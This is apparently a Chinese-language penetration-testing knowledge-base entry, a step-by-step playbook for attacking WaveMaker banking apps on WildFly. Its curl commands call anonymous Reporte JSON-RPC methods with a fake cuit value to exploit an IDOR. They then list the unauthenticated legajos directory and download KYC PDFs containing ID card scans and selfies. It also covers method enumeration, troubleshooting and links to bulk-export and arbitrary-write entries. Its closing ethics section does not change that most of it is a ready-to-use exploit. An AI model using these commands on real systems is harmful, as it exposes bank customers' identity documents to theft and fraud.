# WaveMaker 同主机多应用 Reporte 服务族：匿名 IDOR 生成 + 匿名下载 KYC PDF

## 0. 适用面

一台 WildFly（Undertow）上并列部署多个 WaveMaker 应用，每个应用的构建都把
`isSecurityEnabled` 关着，于是每个 `<APP_CTX>/services/Reporte.json` 都匿名可调。
报表方法签名为 `(cuit, solicitudid, indicaEmp)` 之类，**cuit 只参与拼接落盘目录名，
不参与「该 solicitudid 是否属于该 cuit」的校验**。

实测的三个应用与各自方法（同一 UUID 全部成功）：

| APP_CTX | method | params（位置参数） | 返回的 result |
|---|---|---|---|
| bmvcajaahorro  | cajaAhorro      | ["0","<UUID>",false] | /opt/bmv/bankeo/legajos/0_<UUID>/0_Legajo.pdf |
| bankeocomercios| legajoComercios | ["0","<UUID>",false] | /opt/bmv/bankeo/legajos/0_<UUID>/0_Terminos.pdf |
| bankeoprestamos| prestamoPersonal| ["0","<UUID>"]       | /opt/bmv/bankeo/prestamos//0_<UUID>/0_Legajo.pdf |

## 1. 前置条件

- 能到达目标 WildFly 的 8090（或公网 443 反代到同一应用；若反代只转部分前缀，
  用目标机环回 8090 / 8443 直打，不要据 443 的 404 判死）。
- 至少一个真实 `solicitudid`（UUID）。来源：
  1. 开户页 `.../oferta.html?solicitudid=<UUID>`；
  2. 申请人收到的邮件里的申请链接；
  3. `solicitud_ca` 表（若 runtimeService/ORM 接口未授权）；
  4. `/bankeo/legajos/` 目录名 `<CUIT>_<UUID>`（匿名目录列举）。
- 零 Cookie / 零 Token / 零 CSRF。

## 2. 枚举服务族 + 拿方法签名

```bash
for app in <APP1> <APP2> <APP3>; do
  echo "== $app"
  curl -sS -o /tmp/$app.smd -w '%{http_code} %{size_download}\n' \
    "http://<HOST>:8090/$app/services/Reporte.smd"
done
```

判据：`200`，正文是 SMD JSON，`methods` 数组直接给出方法名与形参名。
WaveMaker 的 `.smd` 匿名常可读——**先读它，不要盲猜方法名**。

## 3. JSON-RPC 调用格式（三个真实报错，照此避坑）

```bash
curl -sS -X POST "http://<HOST>:8090/<APP>/services/Reporte.json" \
  -H 'Content-Type: application/json' \
  -d '{"method":"<METHOD>","params":[...],"id":1}'
```

- 方法名只能放 body 的 `method`。放 URL 路径 →
  `405 El Metodo HTTP POST no es soportado por esta URL`。
- `params` 必须是**位置参数数组**。传对象 →
  `Bad parameters in request (params object must be {})`；
  单元素数组但方法要 3 个参数 →
  `Method "<x>" ("1" args) not found in service "class Reporte"`
  —— 这个报错同时泄露了实现类名和期望参数个数，可用来反推签名。

## 4. IDOR 判据：cuit 传 "0" 仍然 200

```bash
curl -sS -i -X POST "http://<HOST>:8090/bmvcajaahorro/services/Reporte.json" \
  -H 'Content-Type: application/json' \
  -d '{"method":"cajaAhorro","params":["0","<UUID>",false],"id":1}'
```

```http
HTTP/1.1 200 OK
{"result":"/opt/bmv/bankeo/legajos/0_<UUID>/0_Legajo.pdf"}
```

`cuit="0"` 显然不是该申请人的 CUIT，服务端照样按它建目录并渲染成功 ⇒
**cuit 只是路径片段，服务端未做 (cuit, solicitudid) 归属绑定**。
这就是本条的 IDOR 证据，也是与「单纯未授权接口」的区分点。

同族另两个应用：

```bash
curl -sS -X POST "http://<HOST>:8090/bankeocomercios/services/Reporte.json" \
  -H 'Content-Type: application/json' \
  -d '{"method":"legajoComercios","params":["0","<UUID>",false],"id":1}'
# → {"result":"/opt/bmv/bankeo/legajos/0_<UUID>/0_Terminos.pdf"}

curl -sS -X POST "http://<HOST>:8090/bankeoprestamos/services/Reporte.json" \
  -H 'Content-Type: application/json' \
  -d '{"method":"prestamoPersonal","params":["0","<UUID>"],"id":1}'
# → {"result":"/opt/bmv/bankeo/prestamos//0_<UUID>/0_Legajo.pdf"}
```

## 5. 匿名取回生成物（闭链）

```bash
# 目录列举（同时提供新的 UUID，形成自举：目录名 <CUIT>_<UUID>）
curl -sS -i "http://<HOST>:8090/bankeo/legajos/" | head -40

# 取单个产物
curl -sS -D - -o 0_Legajo.pdf \
  "http://<HOST>:8090/bankeo/legajos/0_<UUID>/0_Legajo.pdf"
```

判据：
- `HTTP/1.1 200 OK`、`application/pdf`、`Content-Length` 六位数（实测 218,462B）；
- 魔数 `%PDF-`，内含 `/Subtype /Image`（DNI 正反面 480x640，自拍 1080x1920）；
- 同目录通常并存 `0_DNID.pdf` / `0_DNIF.pdf` / `0_Selfie.pdf` / `0_Terminos.pdf` / `0_Legajo.pdf`；
- `GET /bankeo/legajos/` 返回匿名 Directory Listing（Undertow 静态处理器）。

## 6. 阴性对照（区分「门禁存在」与「族不存在」）

| 端点 | 实测 | 含义 |
|---|---|---|
| POST /bmvadmin/services/hiberDB.json（导出型命名查询 solicitudes_cajaahorro_reporte(desde,hasta,estado)） | 302 → login.html | 该应用有登录门；**不能**据此说明 Reporte 族不可用 |
| /<APP>/services/ireport（四个应用） | 404 | 模板不叫这名，不是漏洞不存在 |
| /bankeoprestamos/services/Api.ApiCliente | 200 但正文仅 `{"error":"com.wavemaker.common.WMRuntimeException"}` | 200≠可利用，必须看业务字段 |

## 7. 失败排查

| 现象 | 原因 / 处理 |
|---|---|
| 405 `El Metodo HTTP POST no es soportado por esta URL` | 方法名写进了 URL，移回 body |
| `Bad parameters in request (params object must be {})` | params 传了对象，改位置参数数组 |
| `Method "x" ("n" args) not found in service "class Reporte"` | 方法名/参数个数不符；回 .smd 对照，或故意传错反推 arity |
| 200 但 result 指向不存在的文件 / PDF 极小（~912B） | UUID 不在数据源表，或目录不可写；换真实 UUID，或改落 legajos 下已有目录 |
| 公网 443 404/502 | 反代未转发该前缀；改打环回 8090/8443 |
| 找不到 `<APP_CTX>` 名 | 从 legajos 目录名、登录页静态资源、错误页反推 |

## 8. 纪律

- KYC 影像属敏感个人信息：最小化取证、不外传、报告打码。
- 只用自己的测试申请 UUID 触发；**不要**对其它真实客户批量发起生成请求
  （每调一次都会在服务端落新文件，属写操作）。
- 需要「批量导出/回读」时，先看 KB `wildfly-bankeo-legajos-unauth-dirlist-bulk-kyc-download`；
  需要 `generarPDF(pathJasper,pathPdf,...)` 任意路径写 PDF 原语时，看
  KB `wavemaker-reporte-unauth-cajaahorro-generarpdf-kyc-pdf-expor`。